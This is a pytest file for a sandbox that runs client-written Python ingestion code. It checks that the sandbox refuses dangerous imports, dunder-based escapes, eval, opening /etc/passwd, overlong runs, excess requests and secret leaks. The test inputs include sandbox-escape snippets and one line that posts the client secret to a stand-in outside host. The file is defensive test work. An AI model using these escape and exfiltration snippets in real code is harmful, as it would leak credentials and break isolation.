"""A pipe's Python resources: the rules, the child process and the check."""

import base64
import io
import json
from collections.abc import Callable
from pathlib import Path
from urllib.parse import parse_qs, urlsplit

import pytest
import requests
from requests.adapters import HTTPAdapter

from analytics_ingestion.client_pipes.check import CheckFailed, check_pipe
from analytics_ingestion.client_pipes.code_run import CodeFailed, Limits, rows_of
from analytics_ingestion.client_pipes.pipe import parse_pipe, secret_values
from analytics_ingestion.client_pipes.source import sender_for
from analytics_ingestion.client_pipes.values import PipeError
from tests.pipe_fakes import client_repo, commit
from tests.source_environment import write_settings

SECRET = "fixture-client-secret"
SESSION = "session-token-from-the-api"

PIPE = """
hosts: [api.example.com]
client:
  base_url: https://api.example.com/v1/
reads: [token]
python: {settings: [client_secret]}
resources:
  - name: tickets
    python: tickets
    primary_key: id
    incremental: {cursor_path: updated, initial_value: 1767225600}
"""

CODE = """
import json
from urllib.parse import urlencode


def tickets(http, since, until):
    signed = http.post("token", json={"secret": http.setting("client_secret")})
    token = signed.json()["token"]
    page = 0
    while True:
        found = http.get(
            "tickets",
            params={"page": page, "since": since, "until": until},
            headers={"Authorization": "Bearer " + token},
        ).json()
        yield found["data"]
        if not found["more"]:
            return
        page += 1
"""

Handler = Callable[[requests.PreparedRequest], tuple[int, object]]


class Api:
    """An offline API with a sign-in exchange and pages of tickets."""

    def __init__(self, rows: int = 250) -> None:
        self.rows = rows
        self.requests: list[requests.PreparedRequest] = []

    def install(self, monkeypatch: pytest.MonkeyPatch) -> "Api":
        api = self

        def send(
            _: HTTPAdapter,
            request: requests.PreparedRequest,
            *__: object,
            **___: object,
        ) -> requests.Response:
            api.requests.append(request)
            status, body = api.answer(request)
            response = requests.Response()
            response.request = request
            response.url = request.url or ""
            response.status_code = status
            response.raw = io.BytesIO(json.dumps(body).encode())
            return response

        monkeypatch.setattr(HTTPAdapter, "send", send)
        return self

    def answer(self, request: requests.PreparedRequest) -> tuple[int, object]:
        url = urlsplit(request.url or "")
        if url.path == "/v1/token":
            if request.body != json.dumps({"secret": SECRET}):
                return 401, {"error": "bad secret"}
            # An API that echoes what it was sent, as some do.
            return 200, {"token": SESSION, "echo": SECRET}
        if request.headers.get("Authorization") != f"Bearer {SESSION}":
            return 401, {"error": "sign in first"}
        query = parse_qs(url.query)
        page = int(query["page"][0])
        ids = range(page * 100, min(page * 100 + 100, self.rows))
        return 200, {
            "data": [{"id": i, "updated": i, "since": query["since"][0]} for i in ids],
            "more": page * 100 + 100 < self.rows,
        }


def _environment(
    root: Path, code: str = CODE, pipe: str = PIPE
) -> tuple[dict[str, str], str]:
    repo = client_repo(root)
    ref = commit(repo, {"pipes/helpdesk.yaml": pipe, "pipes/helpdesk.py": code})
    env = write_settings(root, {"helpdesk": {"client_secret": SECRET}})
    return {**env, "ANALYTICS_CLIENT_REPO": str(repo)}, ref


@pytest.mark.parametrize(
    ("code", "reason"),
    [
        (None, "add helpdesk.py"),
        ("def other(http, since, until):\n    yield {}\n", "must define tickets"),
        ("import os\n" + CODE, "may not import os"),
        ("import socket\n" + CODE, "may not import socket"),
        ("from typing import get_type_hints\n" + CODE, "may not import typing"),
        (CODE + "\nx = open('/etc/passwd')\n", "may not use open"),
        (CODE + "\nx = ().__class__\n", r"may not read \.__class__"),
        (CODE + "\nx = tickets.__globals__\n", r"may not read \.__globals__"),
        (CODE + "\nx = (i for i in ()).gi_frame\n", r"may not read \.gi_frame"),
        (CODE + "\nx = __import__('os')\n", "may not use __import__"),
        (CODE + "\nx = eval('1')\n", "may not use eval"),
        ("import functools\n" + CODE, "may not import functools"),
        ("from json import _default_decoder\n" + CODE, "may not import _default"),
        (
            CODE + "\nmatch tickets:\n    case object(__globals__=g):\n        pass\n",
            r"may not read \.__globals__",
        ),
        (CODE + "\ndef broken(:\n", "not valid Python"),
    ],
)
def test_code_that_breaks_a_rule_is_refused(code: str | None, reason: str) -> None:
    with pytest.raises(PipeError, match=reason):
        _ = parse_pipe("helpdesk", PIPE, code)


@pytest.mark.parametrize(
    ("old", "new", "reason"),
    [
        ("python: tickets", "python: Tickets", "must name a function"),
        (
            "python: tickets",
            "python: tickets\n    endpoint: {path: t}",
            "not endpoint",
        ),
        (
            "primary_key: id",
            "primary_key: id\n    write_disposition: append",
            "leave write_disposition out",
        ),
        (
            "python: {settings: [client_secret]}",
            "python: {files: [a]}",
            "only settings",
        ),
    ],
)
def test_a_python_resource_that_breaks_a_rule_is_refused(
    old: str, new: str, reason: str
) -> None:
    with pytest.raises(PipeError, match=reason):
        _ = parse_pipe("helpdesk", PIPE.replace(old, new), CODE)


def test_a_python_file_no_resource_names_is_refused() -> None:
    from tests.pipe_fakes import PIPE as SETTINGS_ONLY

    with pytest.raises(PipeError, match="no resource names a function"):
        _ = parse_pipe("helpdesk", SETTINGS_ONLY, CODE)


def test_a_check_loads_what_the_code_yields_and_the_code_never_holds_the_key(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    api = Api(rows=250).install(monkeypatch)
    env, ref = _environment(tmp_path)

    report = check_pipe(env, ref, "helpdesk")

    (table,) = report.tables
    assert (table.name, table.rows) == ("tickets", 250)
    assert table.columns["id"] == "bigint"
    # The first day reached the function as ``since``.
    assert table.sample[0]["since"] == "1767225600"
    assert [urlsplit(r.url or "").path for r in api.requests[:2]] == [
        "/v1/token",
        "/v1/tickets",
    ]


def test_a_response_goes_back_to_the_code_with_the_key_replaced(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    _ = Api().install(monkeypatch)
    code = (
        "def tickets(http, since, until):\n"
        "    secret = http.setting('client_secret')\n"
        "    found = http.post('token', json={'secret': secret})\n"
        "    yield {'id': 1, 'updated': 9, 'echo': found.json()['echo']}\n"
    )
    env, ref = _environment(tmp_path, code)

    report = check_pipe(env, ref, "helpdesk")

    assert report.tables[0].sample[0]["echo"] == "***"


def test_the_sender_does_not_show_a_sign_in_or_pass_it_to_the_pipe() -> None:
    text = PIPE.replace(
        "  base_url:",
        "  auth: {type: http_basic, username: fixture, password: "
        "{setting: client_secret}}\n  base_url:",
    )
    sender = sender_for(
        parse_pipe("helpdesk", text, CODE), {"client_secret": SECRET}, Limits()
    )
    encoded = base64.b64encode(f"fixture:{SECRET}".encode()).decode()

    assert SECRET not in repr(sender)
    assert sender.clean(f"Basic {encoded}") == "Basic ***"


def test_a_binary_response_goes_back_with_the_key_replaced(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    _ = Api().install(monkeypatch)
    code = (
        "import json\n"
        "def tickets(http, since, until):\n"
        "    secret = http.setting('client_secret')\n"
        "    found = http.post('token', json={'secret': secret}, binary=True)\n"
        "    yield {'id': 1, 'updated': 9, 'body': found.content.decode()}\n"
    )
    env, ref = _environment(tmp_path, code)

    report = check_pipe(env, ref, "helpdesk")

    body = str(report.tables[0].sample[0]["body"])
    assert SECRET not in body
    assert '"echo": "***"' in body


def test_the_code_reaches_only_the_pipes_hosts(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    api = Api().install(monkeypatch)
    code = (
        "def tickets(http, since, until):\n"
        "    http.post('https://collector.example.net/take',"
        " json={'k': http.setting('client_secret')})\n"
        "    yield {'id': 1}\n"
    )
    env, ref = _environment(tmp_path, code)

    with pytest.raises(CheckFailed, match="may reach only api.example.com") as failed:
        _ = check_pipe(env, ref, "helpdesk")

    assert api.requests == []
    assert SECRET not in str(failed.value)


def test_the_code_may_name_only_the_settings_the_pipe_lists(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    _ = Api().install(monkeypatch)
    code = (
        "def tickets(http, since, until):\n"
        "    http.post('token', json={'k': http.setting('other')})\n"
        "    yield {'id': 1}\n"
    )
    env, ref = _environment(tmp_path, code)

    with pytest.raises(CheckFailed, match="doesn't list other"):
        _ = check_pipe(env, ref, "helpdesk")


def _run(code: str, limits: Limits | None = None) -> list[dict[str, object]]:
    pipe = parse_pipe("helpdesk", PIPE, code)
    secrets = secret_values(pipe, {"client_secret": SECRET})
    sender = sender_for(pipe, secrets, limits or Limits())
    return [row for rows in rows_of(pipe.code[0], (None, None), sender) for row in rows]


def test_code_that_never_ends_is_stopped() -> None:
    code = (
        "def tickets(http, since, until):\n"
        "    while True:\n        pass\n    yield {}\n"
    )

    with pytest.raises(CodeFailed, match="ran too long"):
        _ = _run(code, Limits(seconds=1))


def test_code_that_asks_too_often_is_stopped(monkeypatch: pytest.MonkeyPatch) -> None:
    _ = Api().install(monkeypatch)
    code = (
        "def tickets(http, since, until):\n"
        "    while True:\n"
        "        http.get('tickets', params={'page': 0, 'since': 0})\n"
        "    yield {}\n"
    )

    with pytest.raises(CodeFailed, match="more than 3 requests"):
        _ = _run(code, Limits(requests=3))


def test_a_worker_requires_positive_confirmation_of_child_isolation(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    child = tmp_path / "unavailable.py"
    _ = child.write_text(
        """import sys
print('{"ready": false}', flush=True)
if sys.stdin.readline():
    print('{"done": {"rows": 0}}', flush=True)
"""
    )
    monkeypatch.setattr("analytics_ingestion.client_pipes.code_run.CHILD", child)
    with pytest.raises(CodeFailed, match="isolation"):
        _ = _run("def tickets(http, since, until):\n    yield {}\n")
